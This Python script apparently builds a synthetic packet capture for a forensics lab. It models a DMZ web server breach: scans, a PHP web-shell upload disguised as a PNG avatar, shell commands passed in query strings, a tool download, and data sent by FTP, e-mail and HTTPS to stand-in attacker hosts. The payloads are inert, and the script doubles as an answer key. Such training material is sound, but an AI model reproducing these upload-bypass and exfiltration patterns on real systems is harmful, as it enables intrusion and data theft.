#!/usr/bin/env python3
"""Generate the Lab 04-04 case capture: a DMZ web server compromised from the Internet.

The capture is what a SPAN of the DMZ switch recorded on 2027-01-19 between 13:00 and 13:12 UTC. All content is
synthetic and inert: the "web shell" is a placeholder that prints a fixed string, the "tool" archive holds two text
files, and the "database dump" is fake rows. Run it to create the case file; do not read the script before you have
answered the questions in the README — it is the answer key in code form.

Usage: python3 gen_intrusion_pcap.py -o case-0119.pcap [--clean]   (--clean: no reordering/retransmission)
"""
from __future__ import annotations

import argparse
import base64
import gzip
import io
import random
import tarfile

from labpcap import Clock, dns_pair, frame, http_post, http_resp, http_get, stamp, tcp_session
from scapy.all import ARP, ICMP, IP, TCP, Ether, IPv6, Raw, wrpcap
from scapy.layers.inet6 import ICMPv6EchoReply, ICMPv6EchoRequest

T0 = 1800363600.0  # 2027-01-19 13:00:00 UTC
WEB = "172.16.50.10"
WEB6 = "2001:db8:0:50::10"
GW = "172.16.50.1"
ATT = "203.0.113.66"
ATT6 = "2001:db8:ffff:66::66"
TOOLS = "198.51.100.66"     # attacker's staging server
RESOLVER = "10.0.100.53"
MAILRELAY = "10.0.100.25"
PASTE = "198.51.100.150"    # paste.example.org
DMZ_HOSTS = [f"172.16.50.{i}" for i in range(1, 21)]
WEB_MAC, GW_MAC = "02:ac:10:32:0a:01", "02:ac:10:32:01:01"

SHELL = (b"<?php /* LAB-WEBSHELL-PLACEHOLDER - inert teaching sample, executes nothing */\n"
         b"echo \"uid=33(www-data) gid=33(www-data) groups=33(www-data)\"; ?>\n")


def tool_archive() -> bytes:
    rng = random.Random(19)  # noqa: S311 - deterministic filler so the archive spans several segments
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        for name, text in (("tool/README.txt", "LAB SAMPLE - placeholder for an attacker toolkit. Inert text.\n" * 30),
                           ("tool/notes.txt", "".join(f"step {i}: placeholder token {rng.getrandbits(64):016x}\n"
                                                      for i in range(300)))):
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mtime = 1800000000
            tf.addfile(info, io.BytesIO(data))
    return gzip.compress(buf.getvalue(), mtime=0)  # fixed gzip timestamp = reproducible hash


def make_dump() -> bytes:
    rows = [f"INSERT INTO customers VALUES ({i},'customer{i}@example.com','LAB-FAKE-{i:05d}');" for i in range(1, 121)]  # noqa: S608 - fake data
    return ("-- LAB FAKE DATABASE DUMP --\n" + "\n".join(rows) + "\n").encode()


def disorder(pkts: list) -> list:
    """Swap the 2nd and 3rd server data segments and retransmit the 2nd one (what real captures look like)."""
    data_idx = [i for i, p in enumerate(pkts) if TCP in p and p[TCP].sport == 8080 and len(p[TCP].payload)]
    if len(data_idx) < 3:
        return pkts
    a, b = data_idx[1], data_idx[2]
    pkts[a], pkts[b] = pkts[b], pkts[a]
    pkts[a].time, pkts[b].time = pkts[b].time, pkts[a].time
    retrans = pkts[b].copy()
    retrans.time = pkts[b].time + 0.2
    pkts.insert(b + 2, retrans)
    return pkts


def build(clean: bool) -> list:
    c = Clock(T0)
    p = []
    # 13:00 ICMP sweep of the DMZ /27 from the attacker (only .1 and .10 answer)
    for i, h in enumerate(DMZ_HOSTS):
        p.append(stamp(frame(ATT, h, ICMP(type=8, id=0x6666, seq=i) / Raw(b"\x00" * 8), ttl=49, ip_id=40000 + i), c,
                       0.01))
        if h in (GW, WEB):
            p.append(stamp(frame(h, ATT, ICMP(type=0, id=0x6666, seq=i) / Raw(b"\x00" * 8), ttl=64), c, 0.001))
    # 13:01 TCP SYN scan of WEB over IPv4 (22 and 80 open, 443 closed, others filtered = no answer)
    c.jump(55)
    for i, port in enumerate((21, 22, 23, 25, 80, 110, 139, 443, 445, 3306, 3389, 8080)):
        p.append(stamp(frame(ATT, WEB, TCP(sport=33333, dport=port, flags="S", seq=1234567, window=1024), ttl=49,
                             ip_id=50000 + i), c, 0.003))
        if port in (22, 80):
            p.append(stamp(frame(WEB, ATT, TCP(sport=port, dport=33333, flags="SA", seq=9000, ack=1234568)), c))
            p.append(stamp(frame(ATT, WEB, TCP(sport=33333, dport=port, flags="R", seq=1234568), ttl=49), c))
        elif port == 443:
            p.append(stamp(frame(WEB, ATT, TCP(sport=port, dport=33333, flags="RA", seq=0, ack=1234568)), c))
    # 13:02 the same scan over IPv6 finds 3306 (MySQL) open - the IPv6 path is not filtered
    c.jump(40)
    p.append(stamp(Ether(src=GW_MAC, dst=WEB_MAC) / IPv6(src=ATT6, dst=WEB6, hlim=52) /
                   ICMPv6EchoRequest(id=1, seq=1), c))
    p.append(stamp(Ether(src=WEB_MAC, dst=GW_MAC) / IPv6(src=WEB6, dst=ATT6, hlim=64) /
                   ICMPv6EchoReply(id=1, seq=1), c))
    for port in (22, 80, 3306):
        p.append(stamp(Ether(src=GW_MAC, dst=WEB_MAC) / IPv6(src=ATT6, dst=WEB6, hlim=52) /
                       TCP(sport=33334, dport=port, flags="S", seq=7654321, window=1024), c, 0.003))
        p.append(stamp(Ether(src=WEB_MAC, dst=GW_MAC) / IPv6(src=WEB6, dst=ATT6, hlim=64) /
                       TCP(sport=port, dport=33334, flags="SA", seq=9100, ack=7654322), c))
        p.append(stamp(Ether(src=GW_MAC, dst=WEB_MAC) / IPv6(src=ATT6, dst=WEB6, hlim=52) /
                       TCP(sport=33334, dport=port, flags="R", seq=7654322), c))
    # 13:04 upload of the "web shell" through a vulnerable upload form
    c.jump(120)
    body = (b"------LABFORM\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"note.php\"\r\n"
            b"Content-Type: image/png\r\n\r\n" + SHELL + b"\r\n------LABFORM--\r\n")
    p += tcp_session(c, ATT, WEB, 41001, 80,
                     [("c", http_post("www.corp.example.com", "/profile/upload.php", body,
                                      ctype="multipart/form-data; boundary=----LABFORM",
                                      ua="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0")),
                      ("s", http_resp(b"<p>Avatar uploaded to /uploads/note.php</p>"))], ttl_c=49, ttl_s=64)
    # 13:05 web shell use
    c.jump(40)
    for sport, cmd, out in ((41002, "id", b"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"),
                            (41003, "uname%20-a", b"Linux web1 6.8.0-lab #1 SMP x86_64 GNU/Linux\n")):
        p += tcp_session(c, ATT, WEB, sport, 80, [("c", http_get("www.corp.example.com", f"/uploads/note.php?c={cmd}",
                                                                 ua="curl/8.5.0")),
                                                  ("s", http_resp(out, ctype="text/plain"))], ttl_c=49, ttl_s=64)
        c.jump(15)
    # 13:06 WEB resolves its gateway (ARP) and the staging host name, then downloads a tool on TCP 8080
    c.jump(30)
    p.append(stamp(Ether(src=WEB_MAC, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, hwsrc=WEB_MAC, psrc=WEB, pdst=GW), c))
    p.append(stamp(Ether(src=GW_MAC, dst=WEB_MAC) / ARP(op=2, hwsrc=GW_MAC, psrc=GW, hwdst=WEB_MAC, pdst=WEB), c))
    p += dns_pair(c, WEB, RESOLVER, "stage.attacker-lab.example", TOOLS, qid=0x7a01, sport=45001)
    dl = tcp_session(c, WEB, TOOLS, 45002, 8080,
                     [("c", http_get("stage.attacker-lab.example:8080", "/t.tgz", ua="Wget/1.21.4")),
                      ("s", http_resp(tool_archive(), ctype="application/octet-stream"))], ttl_c=64, ttl_s=50)
    p += dl if clean else disorder(dl)
    # 13:08 exfiltration 1: FTP (passive) upload of a database dump
    c.jump(90)
    dump = make_dump()
    ctrl_a = [("s", b"220 (vsFTPd 3.0.5)\r\n"), ("c", b"USER drop\r\n"), ("s", b"331 Please specify the password.\r\n"),
              ("c", b"PASS CHANGE_ME_LAB_ONLY\r\n"), ("s", b"230 Login successful.\r\n"), ("c", b"TYPE I\r\n"),
              ("s", b"200 Switching to Binary mode.\r\n"), ("c", b"PASV\r\n"),
              ("s", b"227 Entering Passive Mode (198,51,100,66,195,80).\r\n"), ("c", b"STOR customers.sql\r\n"),
              ("s", b"150 Ok to send data.\r\n")]
    p += tcp_session(c, WEB, TOOLS, 45010, 21, ctrl_a, ttl_s=50, close="none")
    p += tcp_session(c, WEB, TOOLS, 45011, 50000, [("c", dump)], ttl_s=50)
    p += tcp_session(c, WEB, TOOLS, 45012, 21, [("s", b"226 Transfer complete.\r\n"), ("c", b"QUIT\r\n"),
                                                ("s", b"221 Goodbye.\r\n")], ttl_s=50)
    # 13:09 exfiltration 2: e-mail with the application config through the internal relay
    c.jump(60)
    cfg = b"db_host=10.0.100.30\ndb_user=webapp\ndb_password=CHANGE_ME_LAB_ONLY\n"
    msg = (b"From: www-data@web1.corp.example.com\r\nTo: drop@attacker-lab.example\r\nSubject: cfg\r\n"
           b"Date: Tue, 19 Jan 2027 13:09:00 +0000\r\nMIME-Version: 1.0\r\n"
           b"Content-Type: multipart/mixed; boundary=\"B1\"\r\n\r\n--B1\r\nContent-Type: text/plain\r\n\r\nok\r\n"
           b"--B1\r\nContent-Type: application/octet-stream; name=\"app.conf\"\r\nContent-Transfer-Encoding: base64\r\n"
           b"Content-Disposition: attachment; filename=\"app.conf\"\r\n\r\n" + base64.encodebytes(cfg).replace(b"\n", b"\r\n")
           + b"--B1--\r\n.\r\n")
    smtp = [("s", b"220 relay.corp.example.com ESMTP\r\n"), ("c", b"HELO web1\r\n"), ("s", b"250 relay.corp.example.com\r\n"),
            ("c", b"MAIL FROM:<www-data@web1.corp.example.com>\r\n"), ("s", b"250 2.1.0 Ok\r\n"),
            ("c", b"RCPT TO:<drop@attacker-lab.example>\r\n"), ("s", b"250 2.1.5 Ok\r\n"), ("c", b"DATA\r\n"),
            ("s", b"354 End data with <CR><LF>.<CR><LF>\r\n"), ("c", msg), ("s", b"250 2.0.0 Ok: queued as 9F2E1\r\n"),
            ("c", b"QUIT\r\n"), ("s", b"221 2.0.0 Bye\r\n")]
    p += tcp_session(c, WEB, MAILRELAY, 45020, 25, smtp)
    # 13:10 exfiltration 3: HTTPS to a paste site (only metadata visible)
    c.jump(60)
    p += dns_pair(c, WEB, RESOLVER, "paste.example.org", PASTE, qid=0x7a02, sport=45030)
    ch = bytes.fromhex("160301") + len(_client_hello_body("paste.example.org")).to_bytes(2, "big") \
        + _client_hello_body("paste.example.org")
    p += tcp_session(c, WEB, PASTE, 45031, 443, [("c", ch), ("s", b"\x16\x03\x03\x00\x04\x0e\x00\x00\x00"),
                                                 ("c", b"\x17\x03\x03\x05\x00" + bytes((i * 13) % 251 for i in range(1280))),
                                                 ("s", b"\x17\x03\x03\x00\x30" + bytes(48))], ttl_s=52)
    return fix_l2(p)


def fix_l2(pkts: list) -> list:
    """The sensor sits on the DMZ segment: off-segment peers appear behind the gateway's MAC address."""
    for pkt in pkts:
        if IP in pkt or IPv6 in pkt:
            ip = pkt[IP] if IP in pkt else pkt[IPv6]
            if not on_dmz(ip.src):
                pkt[Ether].src = GW_MAC
            if not on_dmz(ip.dst):
                pkt[Ether].dst = GW_MAC
    return pkts


def on_dmz(addr: str) -> bool:
    return addr.startswith("172.16.50.") or addr.startswith("2001:db8:0:50:")


def _client_hello_body(sni: str) -> bytes:
    name = sni.encode()
    ext_sni = b"\x00\x00" + (len(name) + 5).to_bytes(2, "big") + (len(name) + 3).to_bytes(2, "big") + b"\x00" \
        + len(name).to_bytes(2, "big") + name
    alpn = b"\x02h2\x08http/1.1"
    ext_alpn = b"\x00\x10" + (len(alpn) + 2).to_bytes(2, "big") + len(alpn).to_bytes(2, "big") + alpn
    ext_sv = b"\x00\x2b\x00\x03\x02\x03\x04"
    exts = ext_sni + ext_alpn + ext_sv
    hello = b"\x03\x03" + bytes(range(32)) + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" + len(exts).to_bytes(2, "big") \
        + exts
    return b"\x01" + len(hello).to_bytes(3, "big") + hello


def main() -> None:
    ap = argparse.ArgumentParser(description="Generate the Lab 04-04 intrusion PCAP")
    ap.add_argument("-o", "--output", default="case-0119.pcap")
    ap.add_argument("--clean", action="store_true", help="no out-of-order / retransmitted segments")
    args = ap.parse_args()
    pkts = build(args.clean)
    wrpcap(args.output, pkts)
    print(f"wrote {len(pkts)} packets to {args.output}")


if __name__ == "__main__":
    main()
